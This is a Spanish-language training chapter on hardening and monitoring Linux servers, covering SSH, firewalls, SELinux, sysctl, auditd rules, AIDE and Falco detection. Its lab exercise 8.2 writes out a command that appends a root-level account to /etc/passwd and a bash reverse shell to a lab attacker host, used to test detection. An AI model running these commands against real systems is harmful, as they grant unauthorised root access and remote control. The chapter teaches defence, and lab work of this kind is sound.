# Capítulo 8. Bastionado y monitorización de Linux

**Nivel:** 🟡 Intermedio · **Tiempo estimado:** 10 horas · **Certificaciones relacionadas:** CompTIA Linux+, Security+, CySA+, RHCSA/RHCE (seguridad), LPIC-3 Security, GCUX (histórica)

## Lo que aprenderás

- Una **metodología** de bastionado basada en estándares (CIS Benchmarks, DISA STIG, guías CCN-STIC) y cómo **medirla** con Lynis y OpenSCAP.
- Actualizaciones automáticas y reducción de la superficie de ataque.
- **SSH** a prueba de bombas, protección contra fuerza bruta (fail2ban, CrowdSec).
- **PAM**, políticas de contraseñas y bloqueo de cuentas.
- **Firewall** con nftables, ufw y firewalld.
- **SELinux** y **AppArmor**: control de acceso obligatorio.
- Endurecimiento del **kernel** (sysctl) y opciones de montaje.
- **auditd**: auditoría detallada para detectar ataques; **FIM** con AIDE.
- Envío de logs centralizado y detección en tiempo real con **eBPF** (Falco, Tetragon).

> 💡 **Analogía.** Bastionar es preparar una casa antes de irte de vacaciones: cerrar ventanas que no usas (servicios), poner buenas cerraduras (SSH, contraseñas), una alarma (auditd, FIM), cámaras que graban en la nube (logs remotos) y dejar solo una llave a quien la necesita (sudo mínimo).

---

## 8.1 Metodología de bastionado

```mermaid
flowchart LR
    A[1. Inventario<br/>¿qué hace este servidor?] --> B[2. Línea base<br/>CIS / STIG / CCN-STIC]
    B --> C[3. Medir<br/>Lynis, OpenSCAP, Wazuh SCA]
    C --> D[4. Aplicar<br/>manual o Ansible]
    D --> E[5. Probar<br/>¿sigue funcionando?]
    E --> F[6. Vigilar desviaciones<br/>FIM, auditd, SCA continuo]
    F --> C
```

### Estándares de referencia

| Guía | Autor | Comentario |
|---|---|---|
| **CIS Benchmarks** | Center for Internet Security | Para cada distribución y versión; dos niveles: **Level 1** (impacto bajo, para todos) y **Level 2** (más estricto). Gratuitos en PDF |
| **DISA STIG** | Departamento de Defensa de EE. UU. | Muy estrictos; con perfiles SCAP automáticos |
| **CCN-STIC** (serie 600/800) | Centro Criptológico Nacional | Referencia en España para el **ENS** (p. ej., guías de bastionado de Ubuntu, RHEL…) |
| **ANSSI** | Agencia francesa | *Recommandations de configuration d'un système GNU/Linux* — excelente y didáctica |

> 📌 **Clave.** No apliques una guía a ciegas: algunas medidas rompen aplicaciones. Aplica primero en un entorno de pruebas, documenta las **excepciones justificadas** y automatiza con **Ansible** (existen roles como `ansible-lockdown` para CIS/STIG) para que todos los servidores queden iguales.

### Medir: Lynis y OpenSCAP

**Lynis** (CISOfy, open source) audita el sistema y da un **índice de bastionado** con sugerencias:

```bash
$ sudo apt install lynis      # o desde el repositorio oficial de CISOfy para la última versión
$ sudo lynis audit system
```

![Resultado de Lynis](capturas/lynis-audit.svg)

**OpenSCAP** evalúa contra perfiles oficiales (CIS, STIG, ANSSI) y genera informes HTML:

```bash
# RHEL / Rocky / Alma
$ sudo dnf install openscap-scanner scap-security-guide
$ oscap info /usr/share/xml/scap/ssg/content/ssg-rl9-ds.xml          # perfiles disponibles
$ sudo oscap xccdf eval --profile xccdf_org.ssgproject.content_profile_cis_server_l1 \
    --report informe-cis.html /usr/share/xml/scap/ssg/content/ssg-rl9-ds.xml
```

**Wazuh SCA** (*Security Configuration Assessment*) hace esto de forma **continua** en todos los agentes y lo muestra en el panel.

---

## 8.2 Actualizaciones y superficie mínima

### Parches automáticos de seguridad

```bash
# Debian/Ubuntu
$ sudo apt install unattended-upgrades
$ sudo dpkg-reconfigure -plow unattended-upgrades
$ cat /etc/apt/apt.conf.d/50unattended-upgrades | grep -A3 Allowed-Origins

# RHEL/Rocky/Alma
$ sudo dnf install dnf-automatic
$ sudo sed -i 's/^upgrade_type.*/upgrade_type = security/; s/^apply_updates.*/apply_updates = yes/' /etc/dnf/automatic.conf
$ sudo systemctl enable --now dnf-automatic.timer
```

> ⚠️ Un parche del kernel no se aplica hasta **reiniciar** (salvo con *livepatch*: Canonical Livepatch, kpatch, TuxCare). Comprueba si hace falta reiniciar: `[ -f /var/run/reboot-required ] && echo "Reinicio pendiente"` (Debian/Ubuntu) o `needs-restarting -r` (RHEL).

### Reducir servicios y paquetes

```bash
$ systemctl list-unit-files --state=enabled --type=service
$ sudo systemctl disable --now avahi-daemon cups bluetooth rpcbind     # si no se usan
$ ss -tulpn                                                            # ¿qué queda escuchando?
$ sudo apt purge telnet rsh-client talk xinetd 2>/dev/null
```

Regla: **cada puerto abierto debe tener un propietario y una justificación**.

---

## 8.3 SSH a prueba de bombas

SSH es la puerta principal de un servidor Linux. Cualquier servidor con el puerto 22 expuesto a Internet recibe **miles de intentos de acceso al día**.

```bash
# /etc/ssh/sshd_config.d/99-bastionado.conf   (los ficheros .d se leen antes; en OpenSSH gana el PRIMER valor encontrado)
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
PubkeyAuthentication yes
AuthenticationMethods publickey
PermitEmptyPasswords no
MaxAuthTries 3
LoginGraceTime 30
MaxSessions 4
ClientAliveInterval 300
ClientAliveCountMax 2
X11Forwarding no
AllowTcpForwarding no
AllowAgentForwarding no
PermitUserEnvironment no
AllowGroups ssh-users
LogLevel VERBOSE                 # registra la huella de la clave usada en cada login
Banner /etc/issue.net
# Algoritmos modernos (consulta ssh-audit para tu versión)
KexAlgorithms mlkem768x25519-sha256,sntrup761x25519-sha512,curve25519-sha256,curve25519-sha256@libssh.org
Ciphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com,aes128-gcm@openssh.com
MACs hmac-sha2-512-etm@openssh.com,hmac-sha2-256-etm@openssh.com
```

```bash
$ sudo groupadd ssh-users && sudo usermod -aG ssh-users analista
$ sudo sshd -t && sudo systemctl reload ssh       # validar la sintaxis ANTES de recargar
$ sudo sshd -T | grep -Ei "permitrootlogin|passwordauthentication"   # configuración efectiva
```

> ⚠️ **No te encierres fuera.** Antes de desactivar las contraseñas, comprueba en **otra sesión** que entras con tu clave. Mantén una sesión abierta mientras pruebas.

Medidas adicionales:

| Medida | Para qué |
|---|---|
| Exponer SSH **solo** a la VPN / red de administración, o tras un **bastión** (*jump host*) | Elimina el ruido de Internet |
| **MFA** en SSH (claves FIDO2 `ed25519-sk`, o PAM con TOTP) | Si roban la clave, no basta |
| **Certificados SSH** (CA de SSH) en lugar de `authorized_keys` sueltos | Gestión centralizada y caducidad de accesos |
| Auditar `authorized_keys` de todos los usuarios | Las claves añadidas por un atacante son persistencia (T1098.004) |
| **ssh-audit** | Analiza algoritmos y configuración de servidores y clientes SSH |

```bash
$ ssh-keygen -t ed25519-sk -O resident -C "analista-yubikey"   # clave ligada a una llave física FIDO2
```

### Protección frente a fuerza bruta: fail2ban y CrowdSec

**fail2ban** lee los logs y bloquea temporalmente en el firewall las IPs con demasiados fallos:

```ini
# /etc/fail2ban/jail.local
[DEFAULT]
bantime  = 1h
findtime = 10m
maxretry = 5
backend  = systemd
banaction = nftables-multiport
ignoreip = 127.0.0.1/8 10.10.0.0/24

[sshd]
enabled = true

[recidive]           # reincidentes: bloqueo de una semana
enabled  = true
bantime  = 1w
findtime = 1d
```

```bash
$ sudo systemctl enable --now fail2ban
$ sudo fail2ban-client status sshd
```

**CrowdSec** es una alternativa moderna y colaborativa: comparte (de forma anónima) las IPs maliciosas detectadas por su comunidad y aplica bloqueos mediante *bouncers* (firewall, Nginx, Cloudflare…).

---

## 8.4 PAM, contraseñas y bloqueo de cuentas

**PAM** (*Pluggable Authentication Modules*) es el sistema modular de autenticación de Linux: cada servicio (login, sshd, sudo) tiene su configuración en `/etc/pam.d/`.

```ini
# /etc/security/pwquality.conf — calidad de contraseñas
minlen = 14
minclass = 3
maxrepeat = 3
dictcheck = 1
enforce_for_root

# /etc/security/faillock.conf — bloqueo tras fallos
deny = 5
unlock_time = 900
fail_interval = 900
audit
```

```bash
$ sudo faillock --user ana          # ver fallos
$ sudo faillock --user ana --reset  # desbloquear
$ sudo chage -M 365 -W 14 ana       # caducidad (las guías modernas, como NIST SP 800-63B, desaconsejan la caducidad periódica forzada salvo sospecha de compromiso)
```

> 📌 **Clave.** En empresas, lo ideal es que los Linux **no tengan cuentas locales de personas**, sino que se integren con un directorio (**SSSD** con Active Directory o FreeIPA) y el acceso privilegiado pase por una solución **PAM** de acceso privilegiado (cap. 33).

---

## 8.5 Firewall local

Aunque haya un firewall de red, **cada servidor debe tener su firewall local** (defensa en profundidad y segmentación interna).

### nftables (el estándar actual)

```bash
# /etc/nftables.conf — política por defecto: denegar entrada
#!/usr/sbin/nft -f
flush ruleset
table inet filtro {
  set admins { type ipv4_addr; flags interval; elements = { 10.10.0.0/24 } }

  chain input {
    type filter hook input priority 0; policy drop;
    ct state established,related accept
    ct state invalid drop
    iif "lo" accept
    ip protocol icmp icmp type { echo-request, destination-unreachable, time-exceeded } limit rate 10/second accept
    meta l4proto ipv6-icmp accept
    tcp dport 22 ip saddr @admins ct state new accept
    tcp dport { 80, 443 } ct state new accept
    limit rate 5/minute log prefix "nft-drop: " level info
  }
  chain forward { type filter hook forward priority 0; policy drop; }
  chain output  { type filter hook output priority 0; policy accept; }
}
```

```bash
$ sudo nft -c -f /etc/nftables.conf && sudo nft -f /etc/nftables.conf
$ sudo systemctl enable nftables
$ sudo nft list ruleset
```

> 🛡️ **Filtrado de salida (egress).** La política `output accept` es la habitual, pero en servidores críticos conviene **restringir también la salida**: un servidor web no necesita conectarse a cualquier IP de Internet. Restringir la salida corta muchos C2, descargas de herramientas y exfiltraciones.

### ufw y firewalld (interfaces más sencillas)

```bash
# ufw (Ubuntu)
$ sudo ufw default deny incoming && sudo ufw default allow outgoing
$ sudo ufw allow from 10.10.0.0/24 to any port 22 proto tcp
$ sudo ufw allow 443/tcp
$ sudo ufw enable && sudo ufw status verbose

# firewalld (RHEL)
$ sudo firewall-cmd --permanent --add-service=https
$ sudo firewall-cmd --permanent --add-rich-rule='rule family="ipv4" source address="10.10.0.0/24" service name="ssh" accept'
$ sudo firewall-cmd --permanent --remove-service=ssh     # quitar el SSH abierto a todos
$ sudo firewall-cmd --reload && sudo firewall-cmd --list-all
```

---

## 8.6 SELinux y AppArmor: control de acceso obligatorio

Los permisos clásicos de Linux son **discrecionales** (DAC): el dueño decide. Si un atacante compromete el proceso de Nginx (usuario `www-data`), puede hacer todo lo que ese usuario pueda hacer. Los sistemas **MAC** (*Mandatory Access Control*) añaden una capa: **una política del sistema** define qué puede hacer cada programa, independientemente de los permisos.

> 💡 **Analogía.** Los permisos normales dicen «este empleado tiene llave de estas salas». SELinux/AppArmor añaden «y el empleado de cocina, aunque tenga llave, **solo puede usar la cocina para cocinar**: no puede sacar cuchillos al parking».

| | **SELinux** | **AppArmor** |
|---|---|---|
| Distribuciones | RHEL, Rocky, Alma, Fedora, Android | Ubuntu, Debian, SUSE |
| Modelo | **Etiquetas** (contextos) en ficheros, procesos, puertos | **Perfiles** por ruta de programa |
| Dificultad | Más potente y complejo | Más sencillo |
| Modos | `enforcing` / `permissive` / `disabled` | `enforce` / `complain` |
| Comandos | `getenforce`, `sestatus`, `ls -Z`, `ps -Z`, `semanage`, `restorecon`, `audit2why` | `aa-status`, `aa-enforce`, `aa-complain`, `aa-logprof` |

```bash
# SELinux: ¿está activo?
$ getenforce
Enforcing
$ ps -eZ | grep nginx
system_u:system_r:httpd_t:s0    1012 ?  00:00:00 nginx
# Nginx no puede leer /home aunque los permisos lo permitan: la política de httpd_t no lo deja
$ sudo ausearch -m AVC -ts recent | audit2why     # ¿qué ha bloqueado SELinux y por qué?
# Permitir a nginx conectarse a la red (booleano), en vez de desactivar SELinux:
$ sudo setsebool -P httpd_can_network_connect on
```

```bash
# AppArmor
$ sudo aa-status
$ sudo aa-enforce /etc/apparmor.d/usr.sbin.nginx
```

> ⚠️ **El error más común del mundo:** «la aplicación no funciona → `setenforce 0` (desactivar SELinux)». **No lo hagas.** Usa `audit2why`/`audit2allow` para entender el bloqueo y ajustar la política. SELinux ha bloqueado numerosos exploits reales en contenedores y servicios web.

---

## 8.7 Endurecimiento del kernel y del sistema de ficheros

### sysctl

```ini
# /etc/sysctl.d/99-bastionado.conf
# Red
net.ipv4.ip_forward = 0                       # no actuar como router (salvo que lo sea)
net.ipv4.conf.all.accept_redirects = 0
net.ipv4.conf.all.send_redirects = 0
net.ipv4.conf.all.accept_source_route = 0
net.ipv4.conf.all.rp_filter = 1               # anti-spoofing
net.ipv4.conf.all.log_martians = 1
net.ipv4.tcp_syncookies = 1                   # mitigar SYN flood
net.ipv4.icmp_echo_ignore_broadcasts = 1
net.ipv6.conf.all.accept_redirects = 0
net.ipv6.conf.all.accept_ra = 0               # si no usas autoconfiguración IPv6
# Kernel
kernel.randomize_va_space = 2                 # ASLR completo
kernel.kptr_restrict = 2                      # ocultar direcciones del kernel
kernel.dmesg_restrict = 1
kernel.yama.ptrace_scope = 2                  # limitar ptrace (robo de memoria de otros procesos)
kernel.unprivileged_bpf_disabled = 1
kernel.kexec_load_disabled = 1
kernel.sysrq = 0
fs.protected_hardlinks = 1
fs.protected_symlinks = 1
fs.suid_dumpable = 0
```

```bash
$ sudo sysctl --system
$ sysctl kernel.randomize_va_space
```

### Opciones de montaje

```
# /etc/fstab
tmpfs  /tmp      tmpfs  defaults,rw,nosuid,nodev,noexec,size=2G  0 0
tmpfs  /dev/shm  tmpfs  defaults,rw,nosuid,nodev,noexec           0 0
/dev/mapper/vg-var_tmp /var/tmp ext4 defaults,nosuid,nodev,noexec 0 2
```

`noexec` impide ejecutar binarios directamente desde esas rutas (dificulta muchos ataques automatizados, aunque no es infalible: `bash /tmp/script.sh` sigue funcionando). `nosuid` anula el bit SUID.

### Módulos del kernel

```bash
# Desactivar módulos innecesarios (sistemas de ficheros raros, protocolos)
$ printf "install cramfs /bin/false\ninstall freevxfs /bin/false\ninstall usb-storage /bin/false\ninstall dccp /bin/false\ninstall sctp /bin/false\n" | sudo tee /etc/modprobe.d/bastionado.conf
$ lsmod                           # módulos cargados (¿alguno desconocido? → posible rootkit LKM)
```

---

## 8.8 auditd: la caja negra del sistema

**auditd** es el subsistema de auditoría del kernel de Linux. Registra con precisión **llamadas al sistema**, accesos a ficheros, ejecución de comandos y cambios de configuración. Es la fuente principal para detectar ataques en Linux (equivale, en parte, a Sysmon en Windows).

```bash
$ sudo apt install auditd audispd-plugins     # (en RHEL viene instalado)
$ sudo systemctl enable --now auditd
```

### Reglas recomendadas

Las reglas van en `/etc/audit/rules.d/*.rules`. Partir de un conjunto de calidad (por ejemplo, el de **Florian Roth / Neo23x0 «auditd»** o las reglas de **Best Practices** del proyecto) y adaptarlo. Extracto comentado:

```bash
# /etc/audit/rules.d/50-defensa.rules
-D                                   # borrar reglas previas
-b 8192                              # búfer
-f 1                                 # ante fallo: registrar en el kernel (2 = pánico, solo entornos muy críticos)

## Identidad y autenticación
-w /etc/passwd   -p wa -k identidad
-w /etc/shadow   -p wa -k identidad
-w /etc/group    -p wa -k identidad
-w /etc/sudoers  -p wa -k sudoers
-w /etc/sudoers.d/ -p wa -k sudoers
-w /etc/ssh/sshd_config -p wa -k sshd_config

## Persistencia
-w /etc/crontab -p wa -k cron
-w /etc/cron.d/ -p wa -k cron
-w /var/spool/cron/ -p wa -k cron
-w /etc/systemd/system/ -p wa -k systemd
-w /etc/ld.so.preload -p wa -k ld_preload
-w /root/.ssh/ -p wa -k ssh_keys

## Ejecución de comandos (todos los execve). ¡Genera mucho volumen! Filtra si hace falta.
-a always,exit -F arch=b64 -S execve -F auid>=1000 -F auid!=unset -k exec_usuarios
-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=unset -k exec_como_root

## Escalada y cambios de permisos
-a always,exit -F arch=b64 -S setuid,setgid,setreuid,setregid -k cambio_id
-a always,exit -F arch=b64 -S chmod,fchmod,fchmodat -F auid>=1000 -F auid!=unset -k perm_mod

## Módulos del kernel (rootkits LKM)
-a always,exit -F arch=b64 -S init_module,finit_module,delete_module -k modulos
-w /usr/bin/kmod -p x -k modulos

## Conexiones salientes de procesos de servicio (p. ej., www-data = 33): posible reverse shell
-a always,exit -F arch=b64 -S connect -F euid=33 -k web_conexion_saliente

## Hacer la configuración inmutable hasta el reinicio (al final)
-e 2
```

```bash
$ sudo augenrules --load
$ sudo auditctl -l               # reglas activas
$ sudo auditctl -s               # estado
```

### Buscar en los logs de auditoría

```bash
$ sudo ausearch -k identidad -ts today -i          # cambios en passwd/shadow (-i interpreta UIDs)
$ sudo ausearch -k exec_como_root -ts recent -i
$ sudo aureport --summary
$ sudo aureport -x --summary                       # ejecutables más usados
$ sudo aureport --login --failed
```

![ausearch mostrando un cambio en /etc/passwd](capturas/ausearch-identidad.svg)

> 📌 **Clave — el `auid`.** auditd guarda el **auid** (*audit UID* o *login UID*): el usuario con el que **se inició la sesión originalmente**, que **no cambia** aunque luego se haga `sudo` o `su`. Así sabes que fue «ana» quien, tras `sudo -i`, borró un fichero como root.

> 💡 Los logs de auditd son difíciles de leer (varias líneas por evento). **Laurel** (de Hillu) los convierte a JSON enriquecido, ideal para enviar al SIEM.

---

## 8.9 Integridad de ficheros (FIM): AIDE

**AIDE** (*Advanced Intrusion Detection Environment*) crea una base de datos de hashes y atributos de los ficheros críticos y avisa de cualquier cambio.

```bash
$ sudo apt install aide
$ sudo aideinit                                     # crear la base de datos inicial (Debian/Ubuntu)
$ sudo cp /var/lib/aide/aide.db.new /var/lib/aide/aide.db
$ sudo aide --check -c /etc/aide/aide.conf          # comprobar cambios
```

> 📌 La base de datos de AIDE debe guardarse **fuera** del servidor (o en un medio de solo lectura): un atacante con root podría actualizarla para ocultar sus cambios. Wazuh incluye FIM en tiempo real (`syscheck`) y envía los cambios al SIEM, lo que resuelve ese problema.

---

## 8.10 Logs centralizados

Configura **rsyslog** para enviar los logs al SIEM por **TLS**:

```bash
# /etc/rsyslog.d/90-siem.conf
$DefaultNetstreamDriver gtls
$DefaultNetstreamDriverCAFile /etc/ssl/certs/ca-lab.pem
$ActionSendStreamDriverMode 1
$ActionSendStreamDriverAuthMode x509/name
$ActionSendStreamDriverPermittedPeer siem01.empresa.local
*.* @@siem01.empresa.local:6514

# Cola en disco por si el SIEM no está disponible
$ActionQueueType LinkedList
$ActionQueueFileName siemq
$ActionResumeRetryCount -1
$ActionQueueSaveOnShutdown on
```

Y asegúrate de que:

- La **hora** está sincronizada (`timedatectl status` → *System clock synchronized: yes*; usa `chrony` o `systemd-timesyncd` con servidores internos).
- **journald** es persistente: `Storage=persistent` en `/etc/systemd/journald.conf`.
- Los logs locales tienen **rotación** adecuada (`/etc/logrotate.d/`) y retención según la normativa (p. ej., ENS o política interna).

---

## 8.11 Detección en tiempo real con eBPF: Falco y Tetragon

**eBPF** permite ejecutar pequeños programas verificados **dentro del kernel** para observar el sistema con muy poco impacto. Herramientas defensivas basadas en eBPF:

| Herramienta | Qué hace |
|---|---|
| **Falco** (CNCF) | Motor de reglas que detecta comportamientos sospechosos en hosts y **contenedores/Kubernetes** (shell en un contenedor, lectura de `/etc/shadow`, conexiones salientes inesperadas…) |
| **Tetragon** (Cilium) | Observabilidad y **bloqueo** en tiempo real a nivel de kernel |
| **Tracee** (Aqua) | Detección de comportamientos y forense en tiempo de ejecución |
| **EDR comerciales para Linux** | CrowdStrike, Microsoft Defender for Endpoint, SentinelOne, Elastic Defend… usan eBPF |

Ejemplo de regla de Falco:

```yaml
- rule: Shell lanzada por servidor web
  desc: Un proceso de servidor web ha lanzado una shell (posible webshell o RCE)
  condition: >
    spawned_process and proc.name in (bash, sh, dash, zsh) and
    proc.pname in (nginx, apache2, httpd, php-fpm, php, java, node)
  output: >
    Shell sospechosa (usuario=%user.name padre=%proc.pname cmd=%proc.cmdline
    contenedor=%container.name)
  priority: CRITICAL
  tags: [host, container, mitre_execution, T1505.003]
```

---

## 8.12 ¿Y los rootkits?

Herramientas clásicas como **rkhunter** y **chkrootkit** buscan firmas de rootkits conocidos. Son útiles como comprobación rápida pero **limitadas**: un rootkit moderno de kernel puede engañarlas. Lo más fiable:

- Comparar la vista del sistema «desde dentro» con una vista «desde fuera»: arrancar desde un medio limpio o analizar la **memoria** con Volatility (cap. 29).
- Comparar los puertos que dice `ss` con un escaneo externo con `nmap`: si `nmap` ve un puerto abierto que `ss` no muestra, hay algo oculto.
- Verificar paquetes (`rpm -Va`, `debsums`), revisar `/etc/ld.so.preload` y módulos del kernel.
- Activar **Secure Boot** y el modo **lockdown** del kernel para impedir módulos sin firmar.

---

## 8.13 Lista de comprobación de bastionado de Linux

| # | Control | Comando de verificación |
|---|---|---|
| 1 | Sistema actualizado y actualizaciones automáticas de seguridad | `apt list --upgradable` / `dnf check-update` |
| 2 | Solo los servicios necesarios | `ss -tulpn`, `systemctl list-unit-files --state=enabled` |
| 3 | SSH: sin root, sin contraseña, grupos permitidos, algoritmos modernos | `sshd -T`, `ssh-audit` |
| 4 | Protección contra fuerza bruta | `fail2ban-client status` / `cscli decisions list` |
| 5 | Política de contraseñas y bloqueo | `/etc/security/pwquality.conf`, `faillock.conf` |
| 6 | sudo mínimo, sin `NOPASSWD: ALL`, sin binarios «escapables» | `sudo -l -U usuario`, revisar `/etc/sudoers.d` |
| 7 | Sin cuentas UID 0 extra ni cuentas sin contraseña | `awk -F: '$3==0' /etc/passwd` |
| 8 | Firewall local con política por defecto denegar | `nft list ruleset` / `ufw status` |
| 9 | SELinux/AppArmor en modo *enforcing* | `getenforce` / `aa-status` |
| 10 | sysctl endurecido | `sysctl -a \| grep …` |
| 11 | `/tmp` y `/dev/shm` con `nosuid,nodev,noexec` | `findmnt /tmp` |
| 12 | Inventario de SUID/SGID y capacidades | `find -perm -4000`, `getcap -r /` |
| 13 | auditd con reglas y configuración inmutable | `auditctl -s` (enabled 2) |
| 14 | FIM (AIDE/Wazuh) | `aide --check` |
| 15 | Logs enviados a SIEM por TLS, NTP sincronizado | `timedatectl`, `logger test` y buscarlo en el SIEM |
| 16 | Cifrado de disco (LUKS) donde proceda | `lsblk -f` |
| 17 | Agente EDR/XDR instalado | Estado del agente |
| 18 | Copias de seguridad probadas | Restauración de prueba |

## 8.14 Práctica integrada

> 🧪 **Práctica 8.1 — Del suspenso al notable.**
> 1. En SRV-LNX01 ejecuta `sudo lynis audit system` y apunta el **Hardening index**.
> 2. Aplica las secciones 8.2 a 8.10.
> 3. Repite Lynis. Documenta en una tabla: medida, motivo, índice antes/después.
> 4. Opcional: escribe un *playbook* de Ansible que aplique tus cambios a cualquier Ubuntu.

> 🧪 **Práctica 8.2 — Ataque y detección.** Desde WS01 o ATK01:
> 1. Intenta SSH con contraseña → debe fallar (solo clave). Observa `auth.log`.
> 2. Lanza 10 fallos → fail2ban debe bloquearte. Compruébalo con `fail2ban-client status sshd`.
> 3. En el servidor, como un usuario con sudo, añade una línea a `/etc/passwd` (`sudo sh -c 'echo "x:x:0:0::/:/bin/bash" >> /etc/passwd'`). Búscalo con `ausearch -k identidad -i` y en las alertas de Wazuh (FIM). Bórralo.
> 4. Simula una *webshell*: `sudo -u www-data bash -c 'bash -i >& /dev/tcp/10.10.0.66/4444 0>&1'` con `nc -lvnp 4444` escuchando en ATK01. ¿Lo detectó la regla `web_conexion_saliente` de auditd? ¿Y Falco, si lo instalaste?

## Resumen

- Bastiona con **método**: línea base (CIS/STIG/CCN-STIC) → medir (Lynis/OpenSCAP/Wazuh SCA) → aplicar (Ansible) → vigilar.
- **SSH**: solo claves (mejor FIDO2), sin root, grupos permitidos, algoritmos modernos, idealmente no expuesto a Internet.
- **fail2ban/CrowdSec** contra fuerza bruta; **PAM** (pwquality, faillock) para contraseñas.
- **Firewall local** con política por defecto «denegar» y, en servidores críticos, filtrado de **salida**.
- **SELinux/AppArmor** en *enforcing*; nunca desactivarlos «porque molestan».
- **auditd** registra lo importante (identidad, persistencia, ejecución, módulos) y el `auid` identifica al usuario real; **AIDE/Wazuh** vigilan la integridad.
- **Logs remotos por TLS**, hora sincronizada; **eBPF** (Falco, Tetragon) para detección en tiempo real, sobre todo en contenedores.

## Autoevaluación

1. ¿Qué diferencia hay entre CIS Level 1 y Level 2?
2. ¿Por qué `PasswordAuthentication no` reduce tanto el riesgo en SSH?
3. ¿Qué hace la política `policy drop` en la cadena `input` de nftables?
4. Un compañero propone `setenforce 0` porque Nginx no arranca. ¿Qué harías en su lugar?
5. ¿Qué es el `auid` y por qué es tan útil?
6. ¿Por qué hay que guardar la base de datos de AIDE fuera del servidor?
7. ¿Qué detectaría la regla de Falco de la sección 8.11 y qué técnica ATT&CK representa?

<details>
<summary><strong>Soluciones</strong></summary>

1. Level 1: medidas básicas con poco impacto en el funcionamiento. Level 2: defensa en profundidad para entornos sensibles; puede afectar a la funcionalidad.
2. Porque elimina por completo los ataques de fuerza bruta y relleno de credenciales contra contraseñas: sin la clave privada no se puede entrar.
3. Descarta todo el tráfico entrante que no coincida con una regla de aceptación explícita.
4. Revisar los AVC con `ausearch -m AVC | audit2why`, corregir contextos (`restorecon`), activar el booleano adecuado (`setsebool`) o crear un módulo de política mínimo, manteniendo SELinux en *enforcing*.
5. El identificador del usuario que inició sesión originalmente; se conserva tras `sudo`/`su`, por lo que permite atribuir acciones de root a una persona concreta.
6. Porque un atacante con root podría regenerarla para que sus modificaciones no se detecten.
7. Que un proceso de servidor web (nginx, apache, php, java, node) lance una shell: típico de una *webshell* o de explotación remota (T1505.003 *Web Shell*, y ejecución T1059.004).
</details>

## Referencias

- CIS Benchmarks: <https://www.cisecurity.org/cis-benchmarks>
- ANSSI, *Recommandations de sécurité relatives à un système GNU/Linux*.
- CCN-STIC, guías de bastionado para Linux (serie 600/800).
- Lynis: <https://cisofy.com/lynis/> · OpenSCAP: <https://www.open-scap.org> · ssh-audit: <https://github.com/jtesta/ssh-audit>
- Red Hat, *Using SELinux* (documentación oficial).
- Neo23x0 *auditd* rules: <https://github.com/Neo23x0/auditd> · Laurel: <https://github.com/threathunters-io/laurel>
- Falco: <https://falco.org>
